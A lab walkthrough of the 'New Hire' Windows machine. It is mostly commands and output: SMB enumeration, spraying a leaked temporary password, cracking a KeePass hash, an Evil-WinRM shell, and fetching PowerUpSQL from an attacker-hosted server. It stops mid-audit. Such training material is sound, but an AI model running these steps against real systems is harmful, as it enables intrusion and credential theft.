---
title: 'New Hire'
date: '2026-12-08'
excerpt: 'Easy - Windows'
prog: 'Hack Smarter Labs - December 2026'
type: 'labs'
---

<div class="writeup-header">
<div class="writeup-header-text">
<div class="writeup-org">Hack Smarter</div>
<h1 class="writeup-title">New Hire</h1>
<div class="writeup-date">December 2026 &middot; Labs</div>
</div>
</div>
<p class="lead mb-4"><b>OSCP-LK</b><br />
This lab is a hosted version of the OSCP-LK set. OSCP-LK is a set of machines in the style of the PEN 200 labs and exam to help you sharpen your enumeration, creative thinking and exploitation techniques. The machines were designed to be truly "OSCP like" even more than some machines in OSCP like lists.</p>


<h4 class="mb-3">Tasks</h4>
<p class="mb-2"><strong>Question 1:</strong> What is the password of the sysadmin user?</p>
<p class="mb-3">We begin with a Nmap scan.</p>

```console
debian:~/newhire$ nmap -sC -sV -A 10.1.245.146 -Pn
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-08 10:35 +08
Nmap scan report for 10.1.245.146
Host is up (0.30s latency).
Not shown: 995 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|   DNS_Domain_Name: WIN-0MTGMLVOBBO
|   DNS_Computer_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-08T02:36:30+00:00
|_ssl-date: 2026-12-08T02:37:10+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Not valid before: 2026-08-29T19:25:58
|_Not valid after:  2027-02-28T19:25:58
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-12-08T02:36:31
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 85.62 seconds
```

<p class="mb-3">We notice that SMB port 445 and WinRM port 5985 is open. The next step is SMB enumeration by using Netexec to enumerate shares.</p>

```console
r@debian:~/newhire$ nxc smb 10.1.245.146 -u guest -p '' --shares
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\guest: 
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  Share           Permissions     Type       Remark
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  -----           -----------     ----       ------
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  ADMIN$                          DISKTREE   Remote Admin
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  C$                              DISKTREE   Default share
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  HR              READ            DISKTREE   
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  IPC$            READ            IPC        Remote IPC
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  IT                              DISKTREE  
```

<p class="mb-3">We also use Netexec's rid-brute to enumerate users.</p>

```console
user@debian:~/newhire$ nxc smb 10.1.245.146 -u guest -p '' --rid-brute
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\guest: 
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  500: WIN-0MTGMLVOBBO\Administrator (SidTypeUser)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  501: WIN-0MTGMLVOBBO\Guest (SidTypeUser)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  503: WIN-0MTGMLVOBBO\DefaultAccount (SidTypeUser)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  504: WIN-0MTGMLVOBBO\WDAGUtilityAccount (SidTypeUser)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  513: WIN-0MTGMLVOBBO\None (SidTypeGroup)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  1000: WIN-0MTGMLVOBBO\tim.torner (SidTypeUser)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  1001: WIN-0MTGMLVOBBO\jose.castillo (SidTypeUser)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  1002: WIN-0MTGMLVOBBO\fred.green (SidTypeUser)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  1003: WIN-0MTGMLVOBBO\SQLServer2005SQLBrowserUser$WIN-0MTGMLVOBBO (SidTypeAlias)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  1005: WIN-0MTGMLVOBBO\sysadmin (SidTypeUser)
```

<p class="mb-3">Apparently HR stands out as a non-default share which we can read. We use <code>smbclient.py</code> to open it and we find multiple documents.</p>

```console
user@debian:~/newhire$ smbclient.py guest@10.1.245.146 -no-pass
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# use HR
# ls
drw-rw-rw-          0  Fri May 22 01:01:41 2026 .
drw-rw-rw-          0  Mon Aug 31 03:26:19 2026 ..
-rw-rw-rw-        384  Fri May 22 01:01:41 2026 employees.eml
-rw-rw-rw-      20539  Fri May 22 01:01:41 2026 New_Employees.pdf
-rw-rw-rw-      39619  Fri May 22 01:01:41 2026 PerformanceReport.pdf
-rw-rw-rw-      60416  Fri May 22 01:01:41 2026 Recommendation.doc
# mget *
[*] Downloading employees.eml
[*] Downloading New_Employees.pdf
[*] Downloading PerformanceReport.pdf
[*] Downloading Recommendation.doc
# exit
```

<p class="mb-3">Reading <code>New_Employees.pdf</code> gives us the following:</p>

![Newhire1](/images/newhire_hacksmarter_image1.png)

<p class="mb-3">While reading <code>employees.eml</code> contains password for new hires.</p>

```console
user@debian:~/newhire$ cat employees.eml 
From: Fred Green <fred.green@megacorp.com>
To: Lynda Smith <lynda.smith@megacorp.com>
Subject: Employees
Date: Thu, 21 May 2026 10:15:00 -0600
MIME-Version: 1.0
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: 7bit

Accounts for new employees have been set up, temporary password is MegaCorp2026!

They will have to change the password once they login.
```

<p class="mb-3">Earlier in our rid-brute output, we saw the names <code>jose.castillo</code> and <code>tim.torner</code> which are also listed in the <code>New_Employees.pdf</code>. This means we can try the temporary password <code>MegaCorp2026!</code> on these users to see if they are still using it.</p>

```console
user@debian:~/newhire$ nxc smb 10.1.245.146 -u jose.castillo -p 'MegaCorp2026!' --shares
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\jose.castillo:MegaCorp2026! 
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  Share           Permissions     Type       Remark
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  -----           -----------     ----       ------
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  ADMIN$                          DISKTREE   Remote Admin
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  C$                              DISKTREE   Default share
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  HR              READ            DISKTREE   
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  IPC$            READ            IPC        Remote IPC
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  IT                              DISKTREE   
user@debian:~/newhire$ nxc smb 10.1.245.146 -u tim.torner -p 'MegaCorp2026!' --shares
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [*] Windows Server 2022 Build 20348 x64 (name:WIN-0MTGMLVOBBO) (domain:WIN-0MTGMLVOBBO) (signing:False) (SMBv1:False)
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [+] WIN-0MTGMLVOBBO\tim.torner:MegaCorp2026! 
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  [*] Enumerated shares
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  Share           Permissions     Type       Remark
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  -----           -----------     ----       ------
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  ADMIN$                          DISKTREE   Remote Admin
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  C$                              DISKTREE   Default share
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  HR              READ            DISKTREE   
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  IPC$            READ            IPC        Remote IPC
SMB         10.1.245.146    445    WIN-0MTGMLVOBBO  IT              READ            DISKTREE 
```

<p class="mb-3"><code>tim.torner</code> has access to the IT share. We check the contents of this share.</p>

```console
user@debian:~/newhire$ smbclient.py tim.torner:'MegaCorp2026!'@10.1.245.146
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

Type help for list of commands
# use IT
# ls
drw-rw-rw-          0  Fri May 22 01:24:31 2026 .
drw-rw-rw-          0  Mon Aug 31 03:26:19 2026 ..
-rw-rw-rw-    2659594  Fri May 22 01:03:10 2026 cisco_b_install-guide.pdf
-rw-rw-rw-       1996  Fri May 22 01:45:56 2026 Database.kdb
-rw-rw-rw-     450593  Fri May 22 01:03:10 2026 Exchange_migration.pdf
-rw-rw-rw-     833472  Wed Apr 12 07:16:07 2023 PsExec64.exe
-rw-rw-rw-    1483040  Wed Dec 13 23:04:34 2023 putty.exe
-rw-rw-rw-    1202680  Sat Dec 22 09:27:27 2018 readerdc_es_xa_crd_install.exe
-rw-rw-rw-      90831  Fri May 22 01:03:10 2026 Service proposal.pdf
# get Database.kdb
# exit
user@debian:~/newhire$ file Database.kdb 
Database.kdb: Keepass password database 1.x KDB, 6 groups, 6 entries, 600000 key transformation rounds
```

<p class="mb-3">We found a file named <code>Database.kdb</code> and downloaded it, since it might be a Keepass password database. Using keepass2john, we obtain a hash for the masterkey that we can attempt to crack using john.</p>

```console
user@debian:~/newhire$ keepass2john Database.kdb > hash
user@debian:~/newhire$ ls 
challenge_lab_new_hi.ovpn  Database.kdb  employees.eml  hash  New_Employees.pdf  PerformanceReport.pdf  Recommendation.doc
user@debian:~/newhire$ cat hash
Database.kdb:$keepass$*1*600000*0*0b9870a69b6e6425d3168155477ba307*c80096d4bd375da8698c0440bf84ec510fa779aab3b765e7f05cea5a8aaeb4bf*4dbf3321dfd9dba6b57c893c3962f72d*b41fe8996743ffc662b47e9424bfe870e6118f7fd361567a085a5585e91a69fa*1*1872*42a5f56dc9e29b92381f42a5d659f0314cac24ba7b5d71fa63c1bd814510809ef89af14850c9faca774aecdbb92a57c87aa9e20f75bf1c4ed893ecd5a5285b627d32348af3b17399b0bd1c45f2a8ebd4ddff639e67d250e020021d23572e5359631d489941d7d325db63780cd0d403441ba41ee2729f928e375434686aba2c98eab62fc0e34e734831267cb072917eeb6f529e324729cfb75ae9da571b4dfe9130ec7fbefa158168cef8e5ac1ea814d857f7abb5656339e0b65e45c2de7043905547821c045bbbc6f99edba733ddb0390a0f5030dc4f56bc6e85d04d6b25919d0bdcd7785451f4ced3a22b477f1ac1201979af73dd669501761bfb3f03fde263d439d9ed84201d37b21c4410a38dde6f5ebf81e15b099b400ce4b9d4b89d225553b84249a1b1a98313ee7571bf2c08d9069f6b82fcd009f21ea9bd053bc4981a6ece76c32561ff33e6848276792822f838994893a723b73f8d9a6d3577ee8704d816b0d4165a307e626de8fc57950395684cdb7e008f85565bf06bd144daa44bc3103d09477ed3cd0e3a9688f16181b75d9a334cb34a10d7ba48a672490d29d74229061d7324e5cece398320c9ef0c0ae181b9d400e8263caa4a74f04038a8c26a318ec208f93ca7d91696aa3b0a056c9798d826f5ae1e35e38c2cab18e6590af8c4c8924f80b65b46cbb80726cea02f4ede34382d37f4e112e7e21fe62aebc7f92122e7cf6969b18c8d459d8ed51fd8afbaa0f1beb95b9d77a4708a9567bd267d3720e184bd4b7b6300d3a426ee64386e32d855c8d64e955c1011f661dc98bf0fa64bd8a7576b4dda999273467b1731b2622a6c4d3492d40fdb53c81fafdaad9700b6d8b4e750a2848cda522ce313dd3a400de490f7ae0b917884900eddd3a7265c64bbd38eaaf3006df3af904de49afbc2b46c29d672c1512b12b5e5dec311411920465cdf95b2386071d1a09990b43a8394bd0ba9cc487e35527bf8fcd7d71a3e482b65fa630131038f3c0cbe22f3177eb4cda96987371d385a56fc4cbedfeb00755dc1a2cada7e9d3ff7c03ba32ae5acf95077f9b796e7f56712f37ab6554ae5d5e76c4e1c80234036f2163ed2cca8b390d9d44d5591e5ee7cfcb753dc1a1f80be78f9614a9d8e37a62e28e15c5e66a81468e62c0c4802ad4184fe55008b152d7abd55ac46cc3dceaedd89295f6a83d3cd6a36dc6bbd38dc7e8e71fc03548d4de844169c693a92076b670f7f63cf02524d66ee32684f83e09a97932e03514a746038afbe79d83c0f2014828c48c57d605e458041068f59dcf8c4b6666f5d89f824f87ee6afecac60e3d3e368a1d564d27418dc337d0b515a389951bd5b64c2639d47760dbc602c79e70e4e4a14ae2b0b749185559e5274fd61ca1107320be01f3b477eecd719776c2067201a9b776a1862fcf14a7f7e6ac372e9950eb4fd6922380e8985c85765e82c1d8645ba5b3709d61ebea6493b0b9d9fcc8275f3855cf6b99aa649e56f1065f7896a6012e918918793a32241c66d772cb202adcc43acf9e3d805536de192a8c654a2e8437455d371d6081f093a10187114d7d672023f73075d9c317984badbeecc1f69fbaaa75d50654da5c83613167650d9b788ac1e799e118afd023c600d1a80e52a81aa5dfc8778fb939e0fd5bab035b054518727b4052eb669a9de748d01d8c91becd4299a0d36e96b86e869cebf2da4ffd1f330389f132e44e08ada5393976993d41b670b3190af1614008f9999df8835eec75c15a394f743dc761267b308de45569d04e680d4f4f26b83716644bb92a151ab5880ed9beafe062a81abc1cae4ceddd04941b4dfdfdaff90da485b390fd911f8e49385333df149778e76c16315d81569298ae7b2c76459b3b2f0742e771a5361cd77efeba6aa7e064db4c6e42a911e9e9d67623a3e84b01e4d7747c8b5d2f5bf014cb8393213a9f6cf82128f7daf74190e3dbc4d94c217d2ffd5ed023cc465574b4c71f729d818cd704fe4763695c8a65fb30da3cd4cf6e33bb619cec919e08bb6a24ffa43eb0fdd3c35ebca08be8fcb697d82e12eaea7f1cf311f96d32cf35d2f8e1bccb49108fe62a492a8ebe05b172a66e1002a917e03a386f24857bb0581612e1f7ea74529cd2c9bf51693e0237701012daf3e87f23d393d8e2cd2f2d11e3ee38881042b9858960581ffac60c16c1d9b5023160feec3359dc0c90dc08ca3ca4777fee590c3e0201a8f733f8ed2508808670d199d2e84ad6780feb86df0aec82eedb1f10a7f09108dab4626a98266689b3db42b097dea99f45ac2cdc54e30d9305a7b93f995184c05fcbf18938a05febd3c8a9d332bb0d7d92a4234ee82987fdc8286e3a5857f6f06411caf611b34e769f794c0f790dd5dc9dda4e3b27568603540777d351272a3e06c4f17259c46939dd9d4a13c098719fd36777897699e8814a49a988f5fdb5468f8f9b89e97e079903e40ed13777466fb22af905cff363652ac1ccefdb41745b4f2ce64edd086c05383ed0159d057a964fbac507bf4f630924686cc3132fbd9b494feeef8b039c662f1567dcefdd54fb9cf2e3bb3ba02faee589b867ec6efd21379d63a96c2c9538964e8b3d3d1acb7115df38b27edd9aea276a8b3d24bc27d59ba47c8da8deb
user@debian:~/newhire$ john hash --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (KeePass [AES/Argon2 512/512 AVX512F])
Cost 1 (t (rounds)) is 600000 for all loaded hashes
Cost 2 (m) is 0 for all loaded hashes
Cost 3 (p) is 0 for all loaded hashes
Cost 4 (KDF [0=Argon2d 2=Argon2id 3=AES]) is 3 for all loaded hashes
Will run 2 OpenMP threads
Note: Passwords longer than 41 [worst case UTF-8] to 124 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
princess         (Database.kdb)     
1g 0:00:00:00 DONE (2026-12-08 11:29) 25.00g/s 150.0p/s 150.0c/s 150.0C/s iloveyou..princess
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

<p class="mb-3"></p>

```console
user@debian:~/newhire$ kpcli --kdb=Database.kdb 
Provide the master password: *************************
WARNING: There is an entry with a blank title in /General/Windows/!
WARNING: There is an entry with a blank title in /General/Windows/!
WARNING: Multiple entries titled: /General/Windows/!
This is unsupported and may cause data loss!

KeePass CLI (kpcli) v3.8.1 is ready for operation.
Type 'help' for a description of available commands.
Type 'help <command>' for details on individual commands.

kpcli:/> find .
Searching for "." ...
WARNING: There is an entry with a blank title in /General/Windows/!
WARNING: There is an entry with a blank title in /General/Windows/!
WARNING: Multiple entries titled: /General/Windows/!
This is unsupported and may cause data loss!
 - 1 matches found and placed into /_found/
Would you like to show this entry? [y/N] 
=== Entries ===
0. Fred Green                                                             

 Path: /General/Windows/
Title: Fred Green
Uname: 
 Pass: 7ERRI9Q0YEfvJYF
  URL: 
Notes: 

kpcli:/> cd General/Windows
kpcli:/General/Windows> ls
=== Entries ===
0.                                                                        
1.                                                                        
2. Fred Green                                                             
kpcli:/General/Windows> show -f 0

Title: 
Uname: testaccount
 Pass: noodlebooger90000
  URL: 
Notes: 

kpcli:/General/Windows> show -f 1

Title: 
Uname: legacyadmin
 Pass: hrCrazh5zKagLPQiD6wM
  URL: 
Notes: 

kpcli:/General/Windows> show -f 2

Title: Fred Green
Uname: 
 Pass: 7ERRI9Q0YEfvJYF
  URL: 
Notes: 

kpcli:/General/Windows> quit
Please consider supporting kpcli development by sponsoring its author:
https://github.com/sponsors/hightowe
```

<p class="mb-3">We obtained the password for Fred Green. Now we have the credential <code>fred.green</code>:<code>7ERRI9Q0YEfvJYF</code> which we can use to obtain remote shell via Evil-WinRM.</p>

```console
ser@debian:~/newhire$ evil-winrm -i 10.1.245.146 -u fred.green -p '7ERRI9Q0YEfvJYF'
                                        
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Info: Connection successful
*Evil-WinRM* PS C:\Users\fred.green\Documents> whoami /all

USER INFORMATION
----------------

User Name                  SID
========================== ============================================
win-0mtgmlvobbo\fred.green S-1-5-21-2387301235-874641830-263055908-1002


GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users        Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

*Evil-WinRM* PS C:\Users\fred.green\Documents> cd C:\Users
*Evil-WinRM* PS C:\Users> dir


    Directory: C:\Users


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         5/22/2026   7:52 AM                Administrator
d-----         5/21/2026  10:30 AM                fred.green
d-r---         5/21/2026   9:15 AM                Public
---         5/22/2026   8:27 AM                sysadmin.WIN-0MTGMLVOBBO


*Evil-WinRM* PS C:\Users> cd C:\
*Evil-WinRM* PS C:\> dir


    Directory: C:\


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         5/21/2026  10:00 AM                HR
d-----         5/21/2026  10:24 AM                IT
d-----          5/8/2021   1:20 AM                PerfLogs
d-r---         8/30/2026  12:18 PM                Program Files
d-----         5/21/2026  11:18 AM                Program Files (x86)
d-----         5/21/2026  11:01 AM                SQL2025
d-r---         5/22/2026   9:36 AM                Users
d-----         8/30/2026  12:26 PM                Windows
```

<p class="mb-3"><code>fred.green</code> is a standard user and has no <code>SeImpersonatePrivilege</code>. Checking in <code>C:\Users</code> reveals a local user account named <code>sysadmin</code>. In the <code>C:\</code> directory, we can see a folder named <code>SQL2025</code>. Our current assumption is that the <code>sysadmin</code> account is the SQL Server service account.</p>

```console
*Evil-WinRM* PS C:\> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       892
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:1433           0.0.0.0:0              LISTENING       3988
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       408
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       668
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       560
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1180
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       1640
  TCP    0.0.0.0:49668          0.0.0.0:0              LISTENING       2516
  TCP    0.0.0.0:49669          0.0.0.0:0              LISTENING       2104
  TCP    0.0.0.0:49689          0.0.0.0:0              LISTENING       3988
  TCP    0.0.0.0:49698          0.0.0.0:0              LISTENING       648
  TCP    10.1.245.146:139       0.0.0.0:0              LISTENING       4
  TCP    10.1.245.146:5985      10.0.0.247:33302       TIME_WAIT       0
  TCP    10.1.245.146:5985      10.0.0.247:33484       TIME_WAIT       0
  TCP    10.1.245.146:5985      10.0.0.247:33494       ESTABLISHED     4
  TCP    10.1.245.146:5985      10.0.0.247:37996       TIME_WAIT       0
  TCP    10.1.245.146:5985      10.0.0.247:51264       TIME_WAIT       0
  TCP    10.1.245.146:49789     52.123.251.75:443      SYN_SENT        2524
  TCP    10.1.245.146:49792     13.220.36.112:443      SYN_SENT        2760
  TCP    10.1.245.146:49793     135.233.95.144:443     SYN_SENT        4888
  TCP    10.1.245.146:49794     135.233.95.144:443     SYN_SENT        4212
  TCP    [::]:135               [::]:0                 LISTENING       892
  TCP    [::]:445               [::]:0                 LISTENING       4
  TCP    [::]:1433              [::]:0                 LISTENING       3988
  TCP    [::]:3389              [::]:0                 LISTENING       408
  TCP    [::]:5985              [::]:0                 LISTENING       4
  TCP    [::]:47001             [::]:0                 LISTENING       4
  TCP    [::]:49664             [::]:0                 LISTENING       668
  TCP    [::]:49665             [::]:0                 LISTENING       560
  TCP    [::]:49666             [::]:0                 LISTENING       1180
  TCP    [::]:49667             [::]:0                 LISTENING       1640
  TCP    [::]:49668             [::]:0                 LISTENING       2516
  TCP    [::]:49669             [::]:0                 LISTENING       2104
  TCP    [::]:49689             [::]:0                 LISTENING       3988
  TCP    [::]:49698             [::]:0                 LISTENING       648
  UDP    0.0.0.0:123            *:*                                    2580
  UDP    0.0.0.0:1434           *:*                                    2740
  UDP    0.0.0.0:3389           *:*                                    408
  UDP    0.0.0.0:5353           *:*                                    1572
  UDP    0.0.0.0:5355           *:*                                    1572
  UDP    0.0.0.0:59321          *:*                                    1572
  UDP    0.0.0.0:64664          *:*                                    1572
  UDP    10.1.245.146:137       *:*                                    4
  UDP    10.1.245.146:138       *:*                                    4
  UDP    127.0.0.1:50313        127.0.0.1:50313                        2336
  UDP    [::]:123               *:*                                    2580
  UDP    [::]:1434              *:*                                    2740
  UDP    [::]:3389              *:*                                    408
  UDP    [::]:5353              *:*                                    1572
  UDP    [::]:5355              *:*                                    1572
  UDP    [::]:59321             *:*                                    1572
  UDP    [::]:64664             *:*                                    1572
```

<p class="mb-3">Running <code>netstat -ano</code> reveals that port 1433 which belongs to the SQL Server is listening internally and is not exposed externally, which also explains why Nmap did not show it. We first attempt to connect to the SQL Server locally.</p>

```console
*Evil-WinRM* PS C:\> sqlcmd -S localhost -Q "SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin')"
SQLCMD.EXE : Sqlcmd: Error: Microsoft ODBC Driver 18 for SQL Server : SSL Provider: The certificate chain was issued by an authority that is not trusted.
    + CategoryInfo          : NotSpecified: (Sqlcmd: Error: ...is not trusted.:String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
.Sqlcmd: Error: Microsoft ODBC Driver 18 for SQL Server : Client unable to establish connection. For solutions related to encryption errors, see https://go.microsoft.com/fwlink/?linkid=2226722.
*Evil-WinRM* PS C:\> sqlcmd -S localhost -No -Q "SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin')"

-------------------------------------------------------------------------------------------------------------------------------- -----------
WIN-0MTGMLVOBBO\fred.green                                                                                                                 0

(1 rows affected)
```

<p class="mb-3">Since our first attempt was not successful due to SSL certificate error, we try again but with an additional <code>-No</code> flag to trust the server certificate wtihout validating it, and it worked. <code>fred.green</code> connects via Windows authentication with no password needed, as his account uses the current Windows session and <code>IS_SRVROLEMEMBER('sysadmin')</code> returns <code>0</code>. This means his account is currently not a sysadmin. We need to download PowerUpSQL.ps1 script on to our machine, run a Python HTTP server, and download it from the active Evil-WinRM session.</p>

```console
cd *Evil-WinRM* PS C:\> cd Users\fred.green
*Evil-WinRM* PS C:\Users\fred.green> iwr -uri http://10.200.136.23:8080/PowerUpSQL.ps1 -outfile PowerUpSQL.ps1
*Evil-WinRM* PS C:\Users\fred.green> dir


    Directory: C:\Users\fred.green


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-r---         5/22/2026  10:20 AM                Desktop
d-r---         5/21/2026  10:30 AM                Documents
d-r---          5/8/2021   1:20 AM                Downloads
d-r---          5/8/2021   1:20 AM                Favorites
d-r---          5/8/2021   1:20 AM                Links
d-r---          5/8/2021   1:20 AM                Music
d-r---          5/8/2021   1:20 AM                Pictures
d-----          5/8/2021   1:20 AM                Saved Games
d-r---          5/8/2021   1:20 AM                Videos
-a----         12/8/2026   5:29 PM        1259564 PowerUpSQL.ps1


*Evil-WinRM* PS C:\Users\fred.green> . .\PowerUpSQL.ps1
*Evil-WinRM* PS C:\Users\fred.green> Invoke-SQLAudit -Instance localhost -Verbose
Verbose: LOADING VULNERABILITY CHECKS.
Verbose: RUNNING VULNERABILITY CHECKS.
Verbose: localhost : RUNNING VULNERABILITY CHECKS...
Verbose: localhost : START VULNERABILITY CHECK: Default SQL Server Login Password
Verbose: localhost : No named instance found.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Default SQL Server Login Password
Verbose: localhost : START VULNERABILITY CHECK: Weak Login Password
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost - Getting supplied login...
Verbose: localhost : Enumerating principal names from 10000 principal IDs..
Verbose: localhost - Performing dictionary attack...
Verbose: localhost - Failed Login: User = sa Password = sa
Verbose: localhost - Failed Login: User = ##MS_SQLResourceSigningCertificate## Password = ##MS_SQLResourceSigningCertificate##
Verbose: localhost - Failed Login: User = ##MS_SQLReplicationSigningCertificate## Password = ##MS_SQLReplicationSigningCertificate##
Verbose: localhost - Failed Login: User = ##MS_SQLAuthenticatorCertificate## Password = ##MS_SQLAuthenticatorCertificate##
Verbose: localhost - Failed Login: User = ##MS_PolicySigningCertificate## Password = ##MS_PolicySigningCertificate##
Verbose: localhost - Failed Login: User = ##MS_SmoExtendedSigningCertificate## Password = ##MS_SmoExtendedSigningCertificate##
Verbose: localhost - Failed Login: User = ##MS_PolicyEventProcessingLogin## Password = ##MS_PolicyEventProcessingLogin##
Verbose: localhost - Failed Login: User = ##MS_PolicyTsqlExecutionLogin## Password = ##MS_PolicyTsqlExecutionLogin##
Verbose: localhost - Failed Login: User = ##MS_AgentSigningCertificate## Password = ##MS_AgentSigningCertificate##
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Weak Login Password
Verbose: localhost : START VULNERABILITY CHECK: PERMISSION - IMPERSONATE LOGIN
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - Logins can be impersonated.
Verbose: localhost : - WIN-0MTGMLVOBBO\fred.green can impersonate the sa sysadmin login.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: PERMISSION - IMPERSONATE LOGIN
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - Server Link
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - No exploitable SQL Server links were found.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - Server Link
Verbose: localhost : START VULNERABILITY CHECK: Excessive Privilege - Trusted Database
Verbose: localhost : CONNECTION SUCCESS.
Verbose: localhost : - No non-default trusted databases were found.
Verbose: localhost : COMPLETED VULNERABILITY CHECK: Excessive Privilege - Trusted Database
